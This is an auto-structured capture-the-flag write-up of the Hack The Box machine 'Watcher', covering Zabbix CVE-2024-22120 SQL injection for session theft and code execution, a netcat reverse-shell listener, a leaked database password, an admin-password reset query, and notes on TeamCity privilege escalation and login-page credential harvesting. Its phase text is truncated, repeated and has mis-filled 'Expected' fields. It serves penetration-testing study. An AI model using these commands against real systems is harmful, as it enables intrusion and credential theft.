# Watcher - HTB Machine Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D772CBFA45287C59`
> Repository: hax1ng/machines
> Original path: watcher/Watcher_writeup.md
> Source: https://github.com/hax1ng/machines/blob/dfb6d56e3cdf3b1d52d3ee90b27c688e014c9081/watcher/Watcher_writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Watcher is a machine running Zabbix (a network monitoring tool) with a vulnerable version susceptible to CVE-2024-22120, a SQL injection that lets you steal an admin session and get remote code execution. From there, we find TeamCity (a CI/CD build server) running as root on localhost, log in with credentials found during enumeration, and abuse its build system to execute commands as root.

## Concept

Reproduce the documented solution for Watcher - HTB Machine Writeup and recover the flag.

## Objective

Reproduce the documented solution for Watcher - HTB Machine Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 8/8 snippets parsed; none executed.

## Indicators

- Grabbing a Guest Session
- Grabbing a Guest Session (command 2)
- Running the Exploit (and Fixing It)
- Running the Exploit (and Fixing It) (command 2)

## Tools

nmap, curl, netcat, python, strings, file

## Phases

### analysis: Grabbing a Guest Session

The Zabbix frontend allows guest access. By logging in as guest and grabbing the session cookie, we get a low-privilege session ID we can use for the exploit. The cookie value is base64-encoded JSON: Which decodes to: The sessionid field is what we need - a valid low-privilege session ID.

```bash
echo eyJzZXNzaW9uaWQiOiI2NmQ3NzE5MzVhYTA4N2NmYmI1MjE4NzZjZWM2MGYzYSIsInNlcnZlckNoZWNrUmVzdWx0Ijp0cnVlLCJzZXJ2ZXJDaGVja1RpbWUiOjE3NzAwOTM1NzMsInNpZ24iOiJlNDBmOWI4MmUwZGQ4Mzg4Nzc5NzY0MTY1NDYwM2FkYzQ3NDcxODY1YTA0ZGM5YTRiNTcyNDQ5ZjA5YWIwNTk1In0= | base64 -d
```

### analysis: Grabbing a Guest Session (command 2)

The Zabbix frontend allows guest access. By logging in as guest and grabbing the session cookie, we get a low-privilege session ID we can use for the exploit. The cookie value is base64-encoded JSON: Which decodes to: The sessionid field is what we need - a valid low-privilege session ID.

Documented artifact:
{
  "sessionid": "66d771935aa087cfbb521876cec60f3a",
  "serverCheckResult": true,
  "serverCheckTime": 1770093573,
  "sign": "e40f9b82e0dd83887797641654603adc47471865a04dc9a4b572449f09ab0595"
}

### exploitation: Running the Exploit (and Fixing It)

CVE-2024-22120 is a time-based blind SQL injection in the Zabbix server's audit log functionality. The exploit connects to the Zabbix trapper port (10051) and uses a crafted clientip field to inject SQL that extracts the admin session ID one character at a time via sleep-based timing. First attempt: The SQLi extraction ran and printed: Then it immediately crashed: What went wrong: The exploit script had a display bug. It prints progress using \r (carriage return) which overwrites the current lin

```bash
python3 CVE-2024-22120-RCE.py --ip {target_ip} --sid 66d771935aa087cfbb521876cec60f3a --hostid 10084
```

**Expected:** KeyError: 'result'

### exploitation: Running the Exploit (and Fixing It) (command 2)

CVE-2024-22120 is a time-based blind SQL injection in the Zabbix server's audit log functionality. The exploit connects to the Zabbix trapper port (10051) and uses a crafted clientip field to inject SQL that extracts the admin session ID one character at a time via sleep-based timing. First attempt: The SQLi extraction ran and printed: Then it immediately crashed: What went wrong: The exploit script had a display bug. It prints progress using \r (carriage return) which overwrites the current lin

Documented artifact:
(!) sessionid=e29cc8d946f1a3135fe7ceec60d0ff0d1a3135fe7ceec60d0ff0d

**Expected:** KeyError: 'result'

### exploitation: Running the Exploit (and Fixing It) (command 3)

CVE-2024-22120 is a time-based blind SQL injection in the Zabbix server's audit log functionality. The exploit connects to the Zabbix trapper port (10051) and uses a crafted clientip field to inject SQL that extracts the admin session ID one character at a time via sleep-based timing. First attempt: The SQLi extraction ran and printed: Then it immediately crashed: What went wrong: The exploit script had a display bug. It prints progress using \r (carriage return) which overwrites the current lin

```bash
python3 CVE-2024-22120-RCE.py --ip zabbix.watcher.vl --hostid 10084 \
  --admin-sid e29cc8d946f1a3135fe7ceec60d0ff0d
```

**Expected:** KeyError: 'result'

### exploitation: Getting a Proper Shell

From the Zabbix RCE shell, we set up a reverse shell: Then upgrade it with the usual trick:

```bash
nc -lvnp 1337  # on attacker
```

### exploitation: Getting a Proper Shell (command 2)

From the Zabbix RCE shell, we set up a reverse shell: Then upgrade it with the usual trick:

```bash
stty raw -echo; fg
export TERM=xterm
```

### flag_recovery: User Flag

The user flag is sitting right in the filesystem root: <REDACTED_FLAG>

```bash
cat /user.txt
```

### enumeration: Enumeration

Checking what's running on the box: Key findings: TeamCity 2024.03.3 is running as root on 127.0.0.1:8111 A TeamCity build agent is also running as root MySQL is running locally with the Zabbix database The Zabbix server config at /usr/local/etc/zabbix_server.conf contains database credentials: These don't work for root or the ubuntu user (no password reuse), but they confirm MySQL access to the Zabbix database.

```bash
ps aux --sort=-rss | head -20
ss -tlnp
```

### enumeration: Enumeration (command 2)

Checking what's running on the box: Key findings: TeamCity 2024.03.3 is running as root on 127.0.0.1:8111 A TeamCity build agent is also running as root MySQL is running locally with the Zabbix database The Zabbix server config at /usr/local/etc/zabbix_server.conf contains database credentials: These don't work for root or the ubuntu user (no password reuse), but they confirm MySQL access to the Zabbix database.

Documented artifact:
DBUser=zabbix
DBPassword=uIy@YyshSuyW%0_puSqA

### analysis: Getting Admin Access to the Zabbix UI

At this point we have a shell as zabbix but we want to poke around the Zabbix web UI as admin too. The CVE-2024-22120 exploit POC includes a second script, CVE-2024-22120-LoginAsAdmin.py, which does a similar time-based SQLi but extracts both the admin session ID *and* the session signing key, then builds a valid admin cookie for you. After commenting out the hardcoded proxy settings in the script (it expects a proxy on port 8083 by default), we run it: This takes a while (it's extracting two 32

```bash
python3 CVE-2024-22120-LoginAsAdmin.py --ip zabbix.watcher.vl \
  --sid 66d771935aa087cfbb521876cec60f3a --hostid 10084
```

### analysis: Resetting the Admin Password via MySQL

Since we already have the Zabbix database credentials, there's actually an easier way to get admin UI access. The Zabbix docs show how to reset the admin password to "zabbix" with a single query: Running that through our shell: Now we can log into Zabbix as Admin / zabbix through the web UI (note: the username is case-sensitive - it's "Admin" not "admin").

Documented artifact:
UPDATE users SET passwd = <REDACTED_SECRET>' WHERE username = 'Admin';

**Expected:** show how to reset the admin password to "zabbix" with a single query: Running that through our shell: Now we can log into Zabbix as Admin / zabbix through the web UI (note: the username is case-sensitive - it's "Admin" not "admin").

## Lessons Learned

- Always decode cookies - the guest session cookie had the session ID we needed right there in base64.
- Watch out for terminal display bugs - the carriage return issue in the exploit script wasted time by making us pass a corrupted session ID. When something looks off, count the characters.
- Check the audit logs - Frank's every-minute logins were a dead giveaway that something automated was running with hardcoded creds. Audit logs tell you who's active and how often.
- Login page poisoning is underrated - if you can write to the web root, you can silently harvest credentials from anyone who logs in. Simple, effective, hard to detect.
- Internal services matter - TeamCity was only on localhost but running as root. Once you have any shell on the box, internal services become your next target.
- CI/CD as root is a bad idea - TeamCity and its build agent should never run as root. A dedicated service account with minimal privileges would have prevented this entire privesc path.
- Don't reuse credentials across services - Frank used the same password for Zabbix and TeamCity. One compromised service gave us the keys to the next.

## Source

- Repository: `hax1ng/machines`
- Path: `watcher/Watcher_writeup.md`
- Commit: `dfb6d56e3cdf3b1d52d3ee90b27c688e014c9081`
- URL: https://github.com/hax1ng/machines/blob/dfb6d56e3cdf3b1d52d3ee90b27c688e014c9081/watcher/Watcher_writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
